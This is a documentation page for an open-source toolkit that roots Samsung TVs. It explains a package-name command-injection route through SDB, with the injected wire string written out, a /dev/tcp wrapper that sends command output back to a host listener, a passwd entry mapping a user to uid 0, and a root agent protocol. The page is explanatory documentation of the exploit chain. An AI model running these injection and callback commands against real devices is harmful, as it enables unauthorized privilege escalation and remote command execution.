# `samsung-tv-root` (Chris Ritsen) overview

`samsung-tv-root` is an Unlicense open-source host controller for Samsung TVs with a TV session by Chris Ritsen (v0.0.13 as documented in its README). It supplies the C# payloads (`SamsungTvArchiveRoot.cs`, `SamsungTvRootAgent.cs`) and the Python host protocol that Vetro adapts. See [comparison.md](comparison.md) for the TizenForge relation.

The repository has several routes:

- **Package-name appinstall route (`SVE-2025-50109`)**: the common starting point for all routes. An SDB `shell` command has a package-name argument with a command substitution and runs the command as the `sdk` user.
- **QN90B**: an FDET physical-memory route.
- **QN90F**: a Mali-G510 `CVE-2025-0072` route.
- **Archive route**: uses Samsung's `/usr/bin/dotnet` with its installed capabilities, a private mount namespace and Samsung's signed-archive launcher (`sdbd-tarlauncher`). This is the route mirrored by Vetro and TizenForge Root in `tizenforge-root-shell` and `tizenforge-root-archive`. It was tested by the project on QN90B and QN90F, not every model.

The host controller is Python 3.12+ with an external Samsung `sdb` executable. The TV session and UEP changes are volatile; the host controller starts a new TV session after TV lifecycle events rather than installing a TV-side boot service.

## Host-side SDB access

`src/samsung_tv_root/sdb.py`:

- Connects with `sdb connect <tv-host>:26101`, checks `sdb devices`, pushes/pulls with `sdb push` / `sdb pull`.
- Sends commands with the Samsung CLI shell form. The wire service is `shell:0 appinstall tpk new2.tpk\`printf${IFS}%s${IFS}<base64>|base64${IFS}-d|bash\`.tpk`:
  - `build_shell_injection(command, gate)` produces `/bin/mkdir /tmp/s-<gate> 2>/dev/null&&{ <command>;}` encoded in base64 with random 8-byte hex gate.
  - The argument is `0 appinstall tpk ` + command (which the Samsung CLI maps to `shell:0 ...`).
  - The length check rejects a command argument over 510 bytes (`SDB_APPINSTALL_MAX_SAFE_BYTES`) and requires staging the command in a script instead.
- `require_shell_injection()` confirms the command form works with timing probes: `/bin/true` versus `/bin/sleep 2`, requiring the delayed call to take at least 1.5 s longer. It distinguishes a TV that immediately closes both command streams (unsupported firmware) from a timing failure.
- `capture(command)` writes a loopback wrapper:
  ```sh
  exec 3<>/dev/tcp/<callback>/<port>; { <command>; } >&3 2>&3; printf '\n[exit:%s]\n' "$?" >&3; exec 3>&-
  ```
  where `<callback>` is the route IP to the TV and `<port>` is an ephemeral listener. If the wrapper is too long for 510 bytes, it stages a script in `/home/owner/share/tmp/sdk_tools/.samsung-tv-root-capture-<token>.sh` via `sdb push`, then runs `. <path>`. It parses the output between the start and `[exit:<code>]`.

### Preflight and archive route (`archive_root.py`)

`archive_root.probe(tv_host, ...)`:

1. Preflight calls `connect`, `require_device`, `require_shell_injection`.
2. `_check_target`:
   - `getcap /usr/bin/dotnet /usr/sbin/sdbd-tarlauncher` and requires effective `cap_setgid+cap_sys_admin` for dotnet and `cap_setgid+cap_setuid` for tarlauncher.
   - Runtime detection: `/usr/bin/dotnet --list-runtimes`; fallback when apphost rejects the option (`exit 255`, `Unknown option --list-runtimes`): resolve `/usr/share/dotnet.tizen/netcoreapp`, parse the version directory and verify `libcoreclr.so` and `System.Private.CoreLib.dll`.
   - `/usr/bin/tar --help | grep -- --to-command`.
   - Records hashes of `/etc/passwd /usr/share/sdbd/public.pem` (`SYSTEM_HASH_COMMAND`) to verify they are unchanged at the end.
3. Generates package name `archive-root-` + 16 hex chars and a 32-byte agent secret.
4. Starts a `RootAgentServer` on the host (bind IP optional; callback host is derived from the route to the TV).
5. Prepares artifacts in a temporary host directory:
   - Openssl generates RSA-2048 `private.pem` / `public.pem`.
   - `passwd` content: `owner:x:0:0:owner:/home/owner:/bin/sh\n`.
   - `root-agent.token`: base64 secret, mode 0600.
   - Rewrites both `.runtimeconfig.json` files for runtime 3.1 (`tfm netcoreapp3.1`, rollForward `LatestPatch`, version `3.1.0`) or 6.0 (`tfm net6.0`, rollForward `Major`, version `6.0.0`).
   - `launch.sh` (tar member `launch.sh`, mode 0600 in upstream's Python artifact prep):
     ```sh
     #!/bin/sh
     exec /usr/bin/dotnet /home/owner/share/tmp/sdk_tools/<package>/SamsungTvRootAgent.dll \
       <callback> <port> /home/owner/share/tmp/sdk_tools/<package>/root-agent.token \
       /home/owner/share/tmp/sdk_tools/<package>
     ```
   - Tar-gz archive containing only `launch.sh`; signature is `openssl dgst -sha256 -sign private.pem archive` (and verified with `openssl dgst -verify public.pem`).
6. Stages files on the TV via `sdb push`:
   - `<package>/SamsungTvArchiveRoot.dll`, `SamsungTvRootAgent.dll`, runtime configs, `public.pem`, `passwd`, `root-agent.token`
   - `on-demand/<package>.tar.gz` and `.signature`
7. Launches `SamsungTvArchiveRoot.dll <package>` through the appinstall capture route.
8. Waits for the agent callback (30 s default), authenticates, pings to obtain UID/capability/SMACK identity, runs optional commands, shuts down (`SHUTDOWN` -> `BYE`).
9. Waits for the launcher command to finish, cleans staging (`rm -rf` package and on-demand files), verifies the files are absent and `/etc/passwd` + `/usr/share/sdbd/public.pem` hashes are unchanged.

## Agent protocol in `samsung-tv-root`

`root_agent.py` implements the server and clients of `SAMSUNG-TV-ROOT/1`. The shared protocol edge cases are in [the agent protocol notes](agent-protocol.md). The upstream behavior is:

- Server sends greeting `SAMSUNG-TV-ROOT/1\t<32-byte nonce hex>\n`.
- Frames carry `\t<hex HMAC-SHA256(secret, nonce || 0x00 || payload)>\n`.
- `AUTH` identity frame has `pid`, `uid`, `euid`, `gid`, `egid`, `cap_eff` and SMACK label base64. The server requires uid/euid/gid/egid all 0 and does not validate the pid sign.
- Commands: `EXEC`/`RESULT`, `PING`/`PONG`, `SHUTDOWN`/`BYE`, plus `READFILE`/`FILE` and `WRITEFILE`/`WROTE` (up to 4 MiB; paths restricted to the staging and runtime directories).
- One active agent connection; commands are serialized behind an async lock.
- The upstream C# agent supports `MaximumCommandTimeoutMilliseconds = 300000`, command length ≤ 64 KiB, output capture 1 MiB per stream, line limit 4 MiB, and kills the command's process group on timeout.

## Relationship to TizenForge and Vetro

See [comparison.md](comparison.md) for the differences between `samsung-tv-root`, Vetro and TizenForge. [vetro.md](vetro.md) describes how Vetro adapts this project.

One invariant is common to all three: the private RSA key never leaves the generating side. The TV only gets `public.pem`, the `passwd` view, the signed `launch.sh` archive, the payload files and a one-session token. The launcher runs under `dotnet` and `sdbd-tarlauncher` with their installed capabilities in a private mount namespace, and system files are verified unchanged afterwards.

## Source references

- Upstream project: [`samsung-tv-root` at commit `1f16770`](https://github.com/chris-ritsen/samsung-tv-root/tree/1f167702fc50b5ef5ae6b51a0195b25139442c7a) (Unlicense; v0.0.13 documented). The source paths in this page refer to this commit.
- License files in the root repository: `crates/tizenforge-root-core/LICENSE-samsung-tv-root`, `crates/tizenforge-root-agent/LICENSE-samsung-tv-root`, `crates/tizenforge-root-archive/LICENSE-samsung-tv-root` and `crates/tizenforge-root-shell/LICENSE-samsung-tv-root`
